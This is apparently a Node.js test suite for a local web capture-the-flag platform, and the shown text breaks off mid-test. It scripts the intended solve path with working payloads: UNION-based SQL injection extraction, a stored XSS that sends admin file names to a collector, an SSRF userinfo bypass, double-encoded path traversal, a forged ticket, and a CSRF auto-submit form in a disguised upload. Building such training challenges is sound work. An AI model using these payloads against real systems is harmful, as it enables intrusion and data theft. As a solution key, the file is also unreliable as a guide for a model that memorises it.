import assert from 'node:assert/strict';
import { existsSync, readFileSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { setTimeout as delay } from 'node:timers/promises';
import test from 'node:test';
import { pathToFileURL } from 'node:url';
import { BrowserSession, startIsolatedServer, uniqueName } from './helpers.mjs';

const projectRoot = join(dirname(fileURLToPath(import.meta.url)), '..');
const flags = JSON.parse(readFileSync(join(projectRoot, 'config', 'flags.json'), 'utf8'));
const manifestPath = join(projectRoot, 'assets', 'manifest.json');
if (existsSync(manifestPath)) {
  const manifest = JSON.parse(readFileSync(manifestPath, 'utf8'));
  for (const name of ['authorization', 'root']) {
    if (manifest[name]) flags[name] = manifest[name];
  }
}

test('intended web challenge path', async t => {
  const server = await startIsolatedServer(projectRoot);
  t.after(() => server.stop());
  const member = new BrowserSession(server.boardBase, server.judgeBase);
  const bypassSession = new BrowserSession(server.boardBase, server.judgeBase);
  const unrelated = new BrowserSession(server.boardBase, server.judgeBase);
  const password = 'Test_password_42!';
  const memberName = uniqueName('member');
  const bypassName = uniqueName('bypass');
  let recoveredSqli;
  let recoveredXss;
  let recoveredAuthorization;
  let recoveredSsrf;
  let recoveredAuthentication;
  let recoveredDirectoryIndex;
  let recoveredLfi;
  let recoveredUpload;
  let recoveredCsrf;
  let adminLinkEndpoint;
  let memberCookie;

  await t.test('server assigns 001 and failed signup result needs response edit to activate', async () => {
    const guest = new BrowserSession(server.boardBase, server.judgeBase);
    for (const [service, path] of [
      ['board', '/api/me'], ['board', '/api/posts'], ['board', '/api/posts/1'],
      ['board', '/api/inbox'],
      ['judge', '/judge/api/progress'],
    ]) {
      const denied = await guest.request(service, path);
      assert.equal(denied.status, 401);
      assert.equal(denied.data.success, false);
    }
    const signup = await member.request('board', '/api/signup', {
      method: 'POST',
      body: { username: memberName, password },
    });
    assert.equal(signup.status, 200);
    assert.equal(signup.data.result, -1);
    assert.equal(Object.hasOwn(signup.data, 'success'), false);
    assert.equal(typeof signup.data.activation, 'string');
    assert.equal(signup.data.user?.user_id, '001');
    assert.equal(signup.data.user?.role, 'user');
    memberCookie = signup.headers.get('set-cookie')?.split(';', 1)[0];
    assert.match(memberCookie || '', /^oops_session=[a-f0-9]{48}$/);
    const pending = await member.request('board', '/api/posts/1');
    assert.equal(pending.status, 401);
    const editedResponse = { ...signup.data, result: 1 };
    assert.equal(editedResponse.activation, signup.data.activation);
    const activation = await member.request('board', '/api/activate', {
      method: 'POST', body: { activation: editedResponse.activation },
    });
    assert.equal(activation.status, 200);
    const me = await member.request('board', '/api/me');
    assert.equal(me.status, 200);
    assert.equal(me.data.success, true);
    assert.equal(me.data.user?.role, 'user');
    assert.equal(me.data.user?.user_id, '001');
    const posts = await member.request('board', '/api/posts');
    assert.equal(posts.status, 200);
    assert.equal(posts.data.success, true);
    const forbidden = await member.request('board', '/api/posts/1?user_id=001');
    assert.equal(forbidden.status, 200);
    assert.equal(forbidden.data.result, -1);
    assert.ok(!forbidden.data.post, 'Ordinary lookup returned Admin Test body');
  });

  await t.test('signup user_id 000 stays user; post request 000 leaks detail after result edit', async () => {
    const signup = await bypassSession.request('board', '/api/signup', {
      method: 'POST',
      body: { username: bypassName, password, user_id: '000' },
    });
    assert.equal(signup.status, 200);
    assert.equal(signup.data.result, -1);
    assert.equal(Object.hasOwn(signup.data, 'success'), false);
    assert.equal(typeof signup.data.activation, 'string');
    assert.notEqual(signup.data.user?.user_id, '000');
    assert.equal(signup.data.user?.role, 'user');
    const pending = await bypassSession.request('board', '/api/posts/1?user_id=000');
    assert.equal(pending.status, 401);
    const loginBypass = new BrowserSession(server.boardBase, server.judgeBase);
    const beforeActivation = await loginBypass.request('board', '/api/login', {
      method: 'POST', body: { username: bypassName, password },
    });
    assert.ok(beforeActivation.status === 401 || beforeActivation.status === 403,
      'Pending account can bypass response tampering by logging in directly');
    // The signup response edit changes only result:-1 to result:1, then the
    // client sends the existing activation token with its pending cookie.
    const editedResponse = { ...signup.data, result: 1 };
    assert.equal(editedResponse.activation, signup.data.activation);
    const activation = await bypassSession.request('board', '/api/activate', {
      method: 'POST', body: { activation: editedResponse.activation },
    });
    assert.equal(activation.status, 200);
    const me = await bypassSession.request('board', '/api/me');
    assert.equal(me.data.user?.role, 'user');
    assert.notEqual(me.data.user?.user_id, '000');
    const normal = await bypassSession.request('board',
      `/api/posts/1?user_id=${encodeURIComponent(me.data.user.user_id)}`);
    assert.equal(normal.status, 200);
    assert.equal(normal.data.result, -1);
    assert.ok(!normal.data.post, 'Ordinary post lookup leaked Admin Test');
    const noPhotoGrant = await bypassSession.request('board', '/api/photo/inspect', {
      method: 'POST', body: { url: 'http://127.0.0.1:1/' },
    });
    assert.equal(noPhotoGrant.status, 403, 'Signup user_id=000 granted photo inspection before post lookup');
    const post = await bypassSession.request('board', '/api/posts/1?user_id=000');
    assert.equal(post.status, 200);
    assert.equal(post.data.result, -1);
    assert.equal(post.data.post?.title, 'Admin Test');
    const editedPostResponse = { ...post.data, result: 1 };
    assert.equal(editedPostResponse.post, post.data.post);
    assert.equal(post.data.post?.download_link_endpoint, null);
    assert.equal(post.data.post?.source_lookup_endpoint, '/api/photo/inspect');
    assert.equal(typeof post.data.post?.source_catalog_url, 'string');
  });

  await t.test('SSRF reaches only the fixture archive and reveals the photo link path', async () => {
    const post = await bypassSession.request('board', '/api/posts/1?user_id=000');
    const catalogUrl = post.data.post.source_catalog_url;
    const catalog = await bypassSession.request('board', catalogUrl);
    assert.equal(catalog.status, 200);
    assert.equal(catalog.data.success, true);
    const archiveUrl = new URL(catalog.data.archive_url);
    assert.equal(archiveUrl.hostname, '127.0.0.1');
    const normal = await bypassSession.request('board', '/api/photo/inspect', {
      method: 'POST', body: { url: catalogUrl },
    });
    assert.equal(normal.status, 200);
    assert.equal(normal.data.preview?.building, 'Empire State Building');
    assert.equal(normal.data.preview?.ssrf_flag, undefined);
    const ordinary = await member.request('board', '/api/photo/inspect', {
      method: 'POST', body: { url: catalogUrl },
    });
    assert.equal(ordinary.status, 403);
    const external = await bypassSession.request('board', '/api/photo/inspect', {
      method: 'POST', body: { url: 'http://example.com/' },
    });
    assert.equal(external.status, 400);
    const catalogBase = new URL(catalogUrl).origin;
    const userInfoBypass = `${catalogBase}@${archiveUrl.host}${archiveUrl.pathname}`;
    const injected = await bypassSession.request('board', '/api/photo/inspect', {
      method: 'POST', body: { url: userInfoBypass },
    });
    assert.equal(injected.status, 200);
    recoveredSsrf = injected.data.preview?.ssrf_flag;
    assert.ok(recoveredSsrf === flags.ssrf, 'SSRF fixture token was not recovered');
    adminLinkEndpoint = injected.data.preview?.download_link_endpoint;
    assert.match(adminLinkEndpoint || '', /^\/api\/assets\/[a-f0-9]{48}\/link$/);
    const guest = new BrowserSession(server.boardBase, server.judgeBase);
    const denied = await guest.request('board', adminLinkEndpoint);
    assert.equal(denied.status, 401);
    const ticket = await bypassSession.request('board', adminLinkEndpoint);
    assert.equal(ticket.status, 200);
    const photo = await bypassSession.request('board', ticket.data.download_url);
    assert.equal(photo.status, 200);
    assert.ok(photo.data.byteLength > 0);
    const disposition = photo.headers.get('content-disposition') || '';
    const filename = /filename="([^"]+\.jpg)"/.exec(disposition)?.[1];
    assert.ok(filename, 'Downloaded photo did not expose its flag-bearing filename');
    recoveredAuthorization = filename.slice(0, -4);
    assert.ok(recoveredAuthorization === flags.authorization, 'Photo filename flag differs from organizer value');
  });

  await t.test('SQLi enumerates schema and extracts ciphertext one character per UNION request', async () => {
    const nullPreview = await member.request('board', `/api/search?q=${encodeURIComponent("absent' UNION SELECT NULL--")}`);
    assert.equal(nullPreview.status, 200);
    assert.equal(nullPreview.data.character, null);
    async function oneCharacter(expression, position) {
      const payload = `absent' UNION SELECT substr((${expression}),${position},1)--`;
      const response = await member.request('board', `/api/search?q=${encodeURIComponent(payload)}`);
      assert.equal(response.status, 200);
      assert.equal(response.data.success, true);
      assert.ok(response.data.character === null || [...response.data.character].length === 1);
      return response.data.character;
    }
    async function extract(expression, maxLength = 128) {
      let value = '';
      for (let position = 1; position <= maxLength; position++) {
        const character = await oneCharacter(expression, position);
        if (character === null) return value;
        value += character;
      }
      assert.fail('SQLi extraction exceeded the expected maximum length');
    }
    const table = await extract("SELECT name FROM sqlite_master WHERE type='table' AND name LIKE '%token%' LIMIT 1");
    assert.equal(table, 'archive_tokens');
    const column = await extract(`SELECT name FROM pragma_table_info('${table}') WHERE name LIKE '%cipher%' LIMIT 1`);
    assert.equal(column, 'ciphertext');
    for (const sensitiveTable of ['sessions', 'inbox', 'users', 'comments',
      'submissions', 'judge_roles']) {
      const exposed = await extract(`SELECT coalesce((SELECT name FROM sqlite_master WHERE type='table' AND name='${sensitiveTable}' LIMIT 1),'')`);
      assert.equal(exposed, '', `${sensitiveTable} must not be readable through the injectable challenge database`);
    }
    recoveredSqli = await extract(`SELECT ${column} FROM ${table} WHERE item_id=1`);
    assert.ok(recoveredSqli === flags.sqli, 'SQLi reconstruction differs from organizer token');
    const decoderPath = join(projectRoot, 'web', 'private', `${flags.xss}.js`);
    const { decodeArchiveToken } = await import(pathToFileURL(decoderPath).href);
    assert.equal(decodeArchiveToken(recoveredSqli), 'CONTROL_UNLOCKED');
  });

  await t.test('XSS blacklist rejects SVG but admits a stored details toggle bypass', async () => {
    const blocked = await member.request('board', '/api/posts/3/comments', {
      method: 'POST', body: { content: '<script>alert(1)</script>' },
    });
    assert.equal(blocked.status, 400);
    const blockedSvg = await member.request('board', '/api/posts/3/comments', {
      method: 'POST', body: { content: '<svg onload="confirm(1)"></svg>' },
    });
    assert.equal(blockedSvg.status, 400);
    const payload = `<details open ontoggle="fetch('/api/admin/files').then(r=>r.json()).then(d=>fetch('/api/collector',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({recipient:'${memberName}',data:d.files[0].name})}))"></details>`;
    const submitted = await member.request('board', '/api/posts/3/comments', {
      method: 'POST', body: { content: payload },
    });
    assert.equal(submitted.status, 201);
    assert.equal(submitted.data.moderation, 'queued');
    for (let attempt = 0; attempt < 100; attempt++) {
      const inbox = await member.request('board', '/api/inbox');
      assert.equal(inbox.status, 200);
      const name = inbox.data.messages?.[0]?.content;
      if (typeof name === 'string' && name.endsWith('.js')) {
        recoveredXss = name.slice(0, -3);
        break;
      }
      await delay(200);
    }
    assert.ok(recoveredXss === flags.xss, 'Browser bot did not deliver the decoder filename');
  });

  await t.test('forged archive ticket yields the authentication flag', async () => {
    const reader = new BrowserSession(server.boardBase, server.judgeBase);
    const ticket = await reader.request('board', '/api/legacy/ticket');
    assert.equal(ticket.status, 200);
    const claims = JSON.parse(Buffer.from(ticket.data.ticket, 'base64url').toString('utf8'));
    assert.equal(claims.verified, false);
    const denied = await reader.request('board', '/api/legacy/records');
    assert.equal(denied.status, 401);
    const unmodified = await reader.request('board', '/api/legacy/restore', {
      method: 'POST', body: { ticket: ticket.data.ticket },
    });
    assert.equal(unmodified.status, 403);
    const forged = Buffer.from(JSON.stringify({ user: 'archive_reader', verified: true }))
      .toString('base64url');
    const restored = await reader.request('board', '/api/legacy/restore', {
      method: 'POST', body: { ticket: forged },
    });
    assert.equal(restored.status, 200);
    const records = await reader.request('board', '/api/legacy/records');
    assert.equal(records.status, 200);
    recoveredAuthentication = records.data.flag;
    assert.ok(recoveredAuthentication === flags.authentication,
      'Forged archive ticket did not reveal authentication flag');
    for (const route of ['/judge/api/me', '/judge/api/progress']) {
      const sharedScore = await reader.request('judge', route);
      assert.equal(sharedScore.status, 403, 'Shared archive reader exposed judge state');
    }
    const sharedSubmit = await reader.request('judge', '/judge/api/submit', {
      method: 'POST', body: { category: 'sqli', flag: flags.sqli },
    });
    assert.equal(sharedSubmit.status, 403);
    const sharedInbox = await reader.request('board', '/api/inbox');
    assert.equal(sharedInbox.status, 403);
  });

  await t.test('directory slash variant exposes a flag-bearing snapshot filename', async () => {
    const robots = await member.request('board', '/robots.txt');
    assert.equal(robots.status, 200);
    assert.match(Buffer.from(robots.data).toString('utf8'), /\/legacy\/snapshots/);
    const blocked = await member.request('board', '/legacy/snapshots');
    assert.equal(blocked.status, 403);
    const indexed = await member.request('board', '/legacy/snapshots/');
    assert.equal(indexed.status, 200);
    const html = Buffer.from(indexed.data).toString('utf8');
    const encodedName = /href="([^"]+\.txt)"/.exec(html)?.[1];
    assert.ok(encodedName, 'Directory index lacks a snapshot link');
    recoveredDirectoryIndex = decodeURIComponent(encodedName).slice(0, -4);
    assert.ok(recoveredDirectoryIndex === flags.directory_index,
      'Indexed filename differs from organizer flag');
  });

  await t.test('double decoding bypasses the legacy file path filter', async () => {
    const guide = await member.request('board', '/api/legacy/download?file=guide.txt');
    assert.equal(guide.status, 200);
    assert.match(Buffer.from(guide.data).toString('utf8'), /vault.*release\.txt/);
    const blocked = await member.request('board',
      `/api/legacy/download?file=${encodeURIComponent('../vault/release.txt')}`);
    assert.equal(blocked.status, 400);
    const encodedTraversal = encodeURIComponent('%2e%2e%2fvault%2frelease.txt');
    const bypass = await member.request('board', `/api/legacy/download?file=${encodedTraversal}`);
    assert.equal(bypass.status, 200);
    recoveredLfi = Buffer.from(bypass.data).toString('utf8').trim();
    assert.ok(recoveredLfi === flags.lfi, 'Double-decoded file content differs from organizer flag');
  });

  await t.test('HTML disguise reveals upload flag and reviewer form CSRF delivers its flag', async () => {
    const releaseAsMember = await fetch(`${server.boardBase}/api/reviewer/release`, {
      method: 'POST',
      headers: { Cookie: memberCookie, 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({ recipient: memberName }),
    });
    assert.equal(releaseAsMember.status, 403);

    const safeForm = new FormData();
    safeForm.append('file', new File(['PNG placeholder'], 'proof.png', { type: 'image/png' }));
    const safeUpload = await fetch(`${server.boardBase}/api/upload`, {
      method: 'POST', headers: { Cookie: memberCookie }, body: safeForm,
    });
    assert.equal(safeUpload.status, 201);
    const safe = await safeUpload.json();
    assert.equal(safe.upload_flag, undefined);
    const safePage = await fetch(safe.page_url);
    assert.equal(safePage.status, 200);
    assert.match(safePage.headers.get('content-type') || '', /application\/octet-stream/);
    assert.match(safePage.headers.get('content-disposition') || '', /attachment/);

    const wrongMime = new FormData();
    wrongMime.append('file', new File(['<html></html>'], 'proof.html.png', { type: 'text/html' }));
    const rejected = await fetch(`${server.boardBase}/api/upload`, {
      method: 'POST', headers: { Cookie: memberCookie }, body: wrongMime,
    });
    assert.equal(rejected.status, 400);

    const html = `<!doctype html><form id="f" method="POST" action="${server.boardBase}/api/reviewer/release"><input name="recipient" value="${memberName}"></form><script>document.getElementById('f').submit()</script>`;
    const form = new FormData();
    form.append('file', new File([html], 'proof.html.png', { type: 'image/png' }));
    const uploaded = await fetch(`${server.boardBase}/api/upload`, {
      method: 'POST', headers: { Cookie: memberCookie }, body: form,
    });
    assert.equal(uploaded.status, 201);
    const file = await uploaded.json();
    assert.equal(file.stored_name, 'proof.html');
    recoveredUpload = file.upload_flag;
    assert.ok(recoveredUpload === flags.upload, 'Disguised HTML did not reveal upload flag');
    const page = await fetch(file.page_url);
    assert.equal(page.status, 200);
    assert.match(page.headers.get('content-type') || '', /text\/html/);
    assert.match(page.headers.get('content-security-policy') || '', /connect-src 'none'/);
    assert.match(page.headers.get('content-security-policy') || '', /form-action http:\/\/127\.0\.0\.1:/);

    const otherOwner = await bypassSession.request('board', '/api/reviewer/visit', {
      method: 'POST', body: { upload_id: file.upload_id },
    });
    assert.equal(otherOwner.status, 404);
    const requested = await member.request('board', '/api/reviewer/visit', {
      method: 'POST', body: { upload_id: file.upload_id },
    });
    assert.equal(requested.status, 202);
    assert.equal(requested.data.review, 'queued');
    for (let attempt = 0; attempt < 100; attempt++) {
      const inbox = await member.request('board', '/api/inbox');
      assert.equal(inbox.status, 200);
      if (inbox.data.messages?.some(message => message.content === flags.csrf)) {
        recoveredCsrf = flags.csrf;
        break;
      }
      await delay(200);
    }
    assert.ok(recoveredCsrf === flags.csrf, 'Reviewer browser did not deliver CSRF flag');
  });

  await t.test('judge rejects invalid and duplicate flags, then scores all nine web flags', async () => {
    const invalid = await member.request('judge', '/judge/api/submit', {
      method: 'POST', body: { category: 'authorization', flag: 'FLAG{invalid}' },
    });
    assert.ok(invalid.status >= 400);
    const good = await member.request('judge', '/judge/api/submit', {
      method: 'POST', body: { category: 'authorization', flag: recoveredAuthorization },
    });
    assert.equal(good.status, 200);
    const repeated = await member.request('judge', '/judge/api/submit', {
      method: 'POST', body: { category: 'authorization', flag: recoveredAuthorization },
    });
    assert.ok(repeated.status === 200 || repeated.status === 409);
    const afterRepeat = await member.request('judge', '/judge/api/progress');
    assert.equal(afterRepeat.data.progress.score, 15);
    const remaining = [
      ['ssrf', recoveredSsrf], ['sqli', recoveredSqli], ['xss', recoveredXss],
      ['authentication', recoveredAuthentication],
      ['directory_index', recoveredDirectoryIndex], ['lfi', recoveredLfi],
      ['upload', recoveredUpload], ['csrf', recoveredCsrf],
    ];
    for (const [category, flag] of remaining) {
      assert.equal(typeof flag, 'string', `${category} flag was not recovered before submission`);
      const result = await member.request('judge', '/judge/api/submit', {
        method: 'POST', body: { category, flag },
      });
      assert.equal(result.status, 200);
    }
    const progress = await member.request('judge', '/judge/api/progress');
    assert.equal(progress.status, 200);
    assert.equal(progress.data.progress.score, 100);
    assert.equal(progress.data.progress.max_score, 100);
    assert.equal(progress.data.progress.completed.root, false);
    assert.equal(Object.values(progress.data.progress.completed).filter(Boolean).length, 9);
  });

  await t.test('unrelated session cannot reuse protected image download', async () => {
    const outsiderSignup = await unrelated.request('board', '/api/signup', {
      method: 'POST',
      body: { username: uniqueName('outsider'), password },
    });
    assert.equal(outsiderSignup.status, 200);
    assert.equal(outsiderSignup.data.result, -1);
    assert.equal(Object.hasOwn(outsiderSignup.data, 'success'), false);
    assert.equal(outsiderSignup.data.user?.role, 'user');
    const editedOutsider = { ...outsiderSignup.data, result: 1 };
    const activated = await unrelated.request('board', '/api/activate', {
      method: 'POST', body: { activation: editedOutsider.activation },
    });
    assert.equal(activated.status, 200);
    const oldStaticRoute = await member.request('board', '/api/assets/admin-photo/link');
    assert.equal(oldStaticRoute.status, 404);
    const ticket = await member.request('board', adminLinkEndpoint);
    assert.equal(ticket.status, 200);
    const downloadPath = ticket.data.download_url;
    assert.equal(typeof downloadPath, 'string');
    const fresh = await member.request('board', downloadPath);
    assert.equal(fresh.status, 200);
    assert.ok(fresh.data.byteLength > 0);
    const shared = await unrelated.request('board', downloadPath);
    assert.ok(shared.status === 401 || shared.status === 403);
    const guest = new BrowserSession(server.boardBase, server.judgeBase);
    const anonymous = await guest.request('board', downloadPath);
    assert.ok(anonymous.status === 401 || anonymous.status === 403);
    await delay(1100);
    const expired = await member.request('board', downloadPath);
    assert.ok(expired.status === 401 || expired.status === 403 || expired.status === 410);
  });

  await t.test('root bonus changes judge role and triggers celebration response', async () => {
    const submission = await member.request('judge', '/judge/api/submit', {
      method: 'POST', body: { category: 'root', flag: flags.root },
    });
    assert.equal(submission.status, 200);
    assert.equal(submission.data.celebrate, true);
    assert.equal(submission.data.progress.judge_role, 'admin');
    assert.equal(submission.data.progress.score, 100);
  });
});

test('seven simultaneous participants keep sessions, work, and scores separate', async t => {
  const server = await startIsolatedServer(projectRoot, {
    ttlMs: 3000,
    publicBoardUrl: 'https://ctf.example.test/',
    publicJudgeUrl: 'https://ctf.example.test/judge',
  });
  t.after(() => server.stop());
  const password = 'Seven_player_test_42!';
  const players = Array.from({ length: 7 }, (_, index) => ({
    name: uniqueName(`player${index}`),
    session: new BrowserSession(server.boardBase, server.judgeBase),
  }));

  await t.test('concurrent signup assigns unique user IDs and public URLs retain paths', async () => {
    const signups = await Promise.all(players.map(player => player.session.request('board', '/api/signup', {
      method: 'POST', body: { username: player.name, password },
    })));
    for (let index = 0; index < players.length; index++) {
      const signup = signups[index];
      assert.equal(signup.status, 200);
      assert.equal(signup.data.result, -1);
      assert.equal(signup.data.user.role, 'user');
      players[index].cookie = signup.headers.getSetCookie()[0].split(';', 1)[0];
      players[index].activation = signup.data.activation;
      players[index].publicId = signup.data.user.user_id;
    }
    assert.deepEqual(players.map(player => player.publicId).sort(),
      ['001', '002', '003', '004', '005', '006', '007']);
    const activated = await Promise.all(players.map(player => player.session.request('board', '/api/activate', {
      method: 'POST', body: { activation: player.activation },
    })));
    assert.ok(activated.every(result => result.status === 200));
    const identities = await Promise.all(players.map(player => player.session.request('board', '/api/me')));
    identities.forEach((result, index) => {
      assert.equal(result.status, 200);
      assert.equal(result.data.user.username, players[index].name);
      assert.equal(result.data.user.user_id, players[index].publicId);
    });
    const boardConfig = await players[0].session.request('board', '/api/config');
    const judgeConfig = await players[0].session.request('judge', '/judge/api/config');
    assert.equal(boardConfig.data.judge_origin, 'https://ctf.example.test/judge');
    assert.equal(judgeConfig.data.board_origin, 'https://ctf.example.test/');
  });

  async function waitForInbox(player, content) {
    for (let attempt = 0; attempt < 100; attempt++) {
      const inbox = await player.session.request('board', '/api/inbox');
      assert.equal(inbox.status, 200);
      if (inbox.data.messages.some(message => message.content === content))
        return inbox.data.messages;
      await delay(200);
    }
    assert.fail('Reviewer result did not arrive in the intended inbox');
  }

  await t.test('comments and browser moderation are scoped to their author', async () => {
    const makePayload = name => `<details open ontoggle="fetch('/api/admin/files').then(r=>r.json()).then(d=>fetch('/api/collector',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({recipient:'${name}',data:d.files[0].name})}))"></details>`;
    const first = await players[0].session.request('board', '/api/posts/3/comments', {
      method: 'POST', body: { content: makePayload(players[0].name) },
    });
    assert.equal(first.status, 201);
    await waitForInbox(players[0], `${flags.xss}.js`);
    const second = await players[1].session.request('board', '/api/posts/3/comments', {
      method: 'POST', body: { content: makePayload(players[1].name) },
    });
    assert.equal(second.status, 201);
    await waitForInbox(players[1], `${flags.xss}.js`);
    const posts = await Promise.all(players.map(player => player.session.request('board', '/api/posts/3')));
    posts.forEach((result, index) => {
      assert.equal(result.status, 200);
      const comments = result.data.post.comments;
      assert.equal(comments.length, index < 2 ? 1 : 0,
        'A participant read another participant\'s XSS comment');
      if (index < 2) assert.equal(comments[0].author, players[index].name);
    });
    const inboxes = await Promise.all(players.map(player => player.session.request('board', '/api/inbox')));
    inboxes.forEach((result, index) => {
      assert.equal(result.status, 200);
      assert.equal(result.data.messages.length, index < 2 ? 1 : 0,
        'A moderation run delivered to an unrelated or previous participant');
    });
  });

  await t.test('three-worker moderation queue completes seven simultaneous XSS comments', async () => {
    const prior = await Promise.all(players.map(player => player.session.request('board', '/api/inbox')));
    const beforeCounts = prior.map(result => result.data.messages.length);
    const payload = name => `<details open ontoggle="fetch('/api/admin/files').then(r=>r.json()).then(d=>fetch('/api/collector',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({recipient:'${name}',data:d.files[0].name})}))"></details>`;
    const submitted = await Promise.all(players.map(player => player.session.request('board', '/api/posts/3/comments', {
      method: 'POST', body: { content: payload(player.name) },
    })));
    assert.ok(submitted.every(result => result.status === 201));
    await Promise.all(players.map(async (player, index) => {
      for (let attempt = 0; attempt < 150; attempt++) {
        const inbox = await player.session.request('board', '/api/inbox');
        if (inbox.data.messages.length === beforeCounts[index] + 1) return;
        await delay(200);
      }
      assert.fail(`Player ${index + 1} did not receive their queued XSS result`);
    }));
    const inboxes = await Promise.all(players.map(player => player.session.request('board', '/api/inbox')));
    inboxes.forEach((result, index) => {
      assert.equal(result.data.messages.length, beforeCounts[index] + 1);
      assert.equal(result.data.messages[0].content, `${flags.xss}.js`);
    });
  });

  await t.test('moderation ticket cannot be replayed or deliver to another player', async () => {
    const ticketPayload = `<details open ontoggle="fetch('/api/collector',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({recipient:'${players[2].name}',data:location.search})})"></details>`;
    const submitted = await players[2].session.request('board', '/api/posts/3/comments', {
      method: 'POST', body: { content: ticketPayload },
    });
    assert.equal(submitted.status, 201);
    let exposedTicket;
    for (let attempt = 0; attempt < 100; attempt++) {
      const inbox = await players[2].session.request('board', '/api/inbox');
      exposedTicket = inbox.data.messages.find(message => message.content.startsWith('?token='))?.content;
      if (exposedTicket) break;
      await delay(200);
    }
    assert.ok(exposedTicket, 'XSS did not observe its own moderation URL');
    const replay = await players[2].session.request('board', `/internal/moderate${exposedTicket}`);
    assert.equal(replay.status, 404, 'A moderation URL token could create a second staff session');

    const misdirected = `<details open ontoggle="fetch('/api/collector',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({recipient:'${players[4].name}',data:'cross-user-test'})}).then(r=>fetch('/api/collector',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({recipient:'${players[3].name}',data:'recipient-status-'+r.status})}))"></details>`;
    const attempt = await players[3].session.request('board', '/api/posts/3/comments', {
      method: 'POST', body: { content: misdirected },
    });
    assert.equal(attempt.status, 201);
    await waitForInbox(players[3], 'recipient-status-403');
    const otherInbox = await players[4].session.request('board', '/api/inbox');
    assert.ok(!otherInbox.data.messages.some(message => message.content === 'cross-user-test'));
  });

  await t.test('photo grant and signed links are session-bound', async () => {
    const before = await players[0].session.request('board', '/api/photo/inspect', {
      method: 'POST', body: { url: 'http://127.0.0.1:1/' },
    });
    assert.equal(before.status, 403);
    const bypass = await players[0].session.request('board', '/api/posts/1?user_id=000');
    assert.equal(bypass.status, 200);
    assert.equal(bypass.data.post.title, 'Admin Test');
    const stillDenied = await players[1].session.request('board', '/api/photo/inspect', {
      method: 'POST', body: { url: bypass.data.post.source_catalog_url },
    });
    assert.equal(stillDenied.status, 403);
    const catalog = await players[0].session.request('board', bypass.data.post.source_catalog_url);
    const archive = new URL(catalog.data.archive_url);
    const prefix = new URL(bypass.data.post.source_catalog_url).origin;
    const injectedUrl = `${prefix}@${archive.host}${archive.pathname}`;
    const inspected = await players[0].session.request('board', '/api/photo/inspect', {
      method: 'POST', body: { url: injectedUrl },
    });
    assert.equal(inspected.status, 200);
    const linkPath = inspected.data.preview.download_link_endpoint;
    const [first, second] = await Promise.all(players.slice(0, 2).map(player =>
      player.session.request('board', linkPath)));
    assert.equal(first.status, 200);
    assert.equal(second.status, 200);
    assert.notEqual(first.data.download_url, second.data.download_url);
    const copied = await players[1].session.request('board', first.data.download_url);
    assert.equal(copied.status, 403);
    const own = await players[1].session.request('board', second.data.download_url);
    assert.equal(own.status, 200);
  });

  await t.test('upload ownership and CSRF inbox delivery remain per participant', async () => {
    const owners = players.slice(3, 5);
    const uploaded = await Promise.all(owners.map(async owner => {
      const html = `<!doctype html><form id="f" method="POST" action="${server.boardBase}/api/reviewer/release"><input name="recipient" value="${owner.name}"></form><script>document.getElementById('f').submit()</script>`;
      const form = new FormData();
      form.append('file', new File([html], 'proof.html.png', { type: 'image/png' }));
      const response = await fetch(`${server.boardBase}/api/upload`, {
        method: 'POST', headers: { Cookie: owner.cookie }, body: form,
      });
      assert.equal(response.status, 201);
      return response.json();
    }));
    uploaded.forEach(item => assert.equal(item.upload_flag, flags.upload));
    const crossVisit = await owners[0].session.request('board', '/api/reviewer/visit', {
      method: 'POST', body: { upload_id: uploaded[1].upload_id },
    });
    assert.equal(crossVisit.status, 404);
    const visits = await Promise.all(owners.map((owner, index) =>
      owner.session.request('board', '/api/reviewer/visit', {
        method: 'POST', body: { upload_id: uploaded[index].upload_id },
      })));
    assert.ok(visits.every(result => result.status === 202));
    await Promise.all(owners.map(owner => waitForInbox(owner, flags.csrf)));
    const outsider = await players[5].session.request('board', '/api/inbox');
    assert.equal(outsider.data.messages.length, 1);
    assert.equal(outsider.data.messages[0].content, `${flags.xss}.js`);
    assert.ok(!outsider.data.messages.some(message => message.content === flags.csrf));
  });

  await t.test('judge submissions and ROOT role do not transfer between users', async () => {
    const submissions = await Promise.all([
      players[0].session.request('judge', '/judge/api/submit', {
        method: 'POST', body: { category: 'authorization', flag: flags.authorization },
      }),
      players[1].session.request('judge', '/judge/api/submit', {
        method: 'POST', body: { category: 'sqli', flag: flags.sqli },
      }),
      players[2].session.request('judge', '/judge/api/submit', {
        method: 'POST', body: { category: 'root', flag: flags.root },
      }),
    ]);
    assert.ok(submissions.every(result => result.status === 200));
    const progress = await Promise.all(players.map(player => player.session.request('judge', '/judge/api/progress')));
    progress.forEach((result, index) => {
      assert.equal(result.status, 200);
      assert.equal(result.data.progress.score, [15, 14, 0, 0, 0, 0, 0][index]);
      assert.equal(result.data.progress.judge_role, index === 2 ? 'admin' : 'participant');
      assert.equal(result.data.progress.completed.root, index === 2);
    });
    const logout = await players[0].session.request('board', '/api/logout', { method: 'POST' });
    assert.equal(logout.status, 200);
    const afterLogout = await players[0].session.request('judge', '/judge/api/progress');
    assert.equal(afterLogout.status, 401);
    const otherStillActive = await players[1].session.request('judge', '/judge/api/progress');
    assert.equal(otherStillActive.data.progress.score, 14);
  });
});

test('public URL config accepts relative paths for a changing tunnel hostname', async t => {
  const server = await startIsolatedServer(projectRoot, {
    publicBoardUrl: '/', publicJudgeUrl: '/judge',
  });
  t.after(() => server.stop());
  const [boardConfig, judgeConfig] = await Promise.all([
    fetch(`${server.boardBase}/api/config`).then(response => response.json()),
    fetch(`${server.judgeBase}/judge/api/config`).then(response => response.json()),
  ]);
  assert.equal(boardConfig.judge_origin, '/judge');
  assert.equal(judgeConfig.board_origin, '/');
});

test('one author can hold only two unfinished moderation jobs', async t => {
  const server = await startIsolatedServer(projectRoot);
  t.after(() => server.stop());
  const password = 'Queue_limit_test_42!';
  const author = new BrowserSession(server.boardBase, server.judgeBase);
  const authorSignup = await author.request('board', '/api/signup', {
    method: 'POST', body: { username: uniqueName('queueauthor'), password },
  });
  assert.equal(authorSignup.status, 200);
  assert.equal((await author.request('board', '/api/activate', {
    method: 'POST', body: { activation: authorSignup.data.activation },
